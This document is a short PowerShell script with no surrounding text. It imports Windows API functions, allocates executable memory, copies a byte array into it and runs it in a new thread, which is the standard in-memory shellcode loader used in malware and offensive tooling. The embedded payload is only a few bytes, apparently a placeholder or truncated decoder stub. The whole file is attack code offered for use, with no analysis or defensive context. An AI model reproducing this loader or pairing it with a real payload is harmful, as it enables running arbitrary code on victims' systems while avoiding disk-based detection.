$c = '[DllImport("kernel32.dll")]public static extern IntPtr VirtualAlloc(IntPtr a, uint b, uint c, uint d);[DllImport("kernel32.dll")]public static extern IntPtr CreateThread(IntPtr a, uint b, IntPtr c, IntPtr d, uint e, IntPtr f);[DllImport("msvcrt.dll")]public static extern IntPtr memset(IntPtr a, uint b, uint c);'
$w = Add-Type -memberDefinition $c -Name "Win32" -namespace Win32Functions -passthru
[Byte[]]$z = 0xbf,0x01,0x02,0x03,0x04,0xdb,0xcf,0xd9,0x74,0x24,0xf4,0x5a,0x31,0xc9
$g = 0x1000
$x = $w::VirtualAlloc(0,0x1000,$g,0x40)
for ($i=0;$i -le ($z.Length-1);$i++) {$w::memset([IntPtr]($x.ToInt32()+$i), $z[$i], 1)}
$w::CreateThread(0,0,$x,0,0,0)
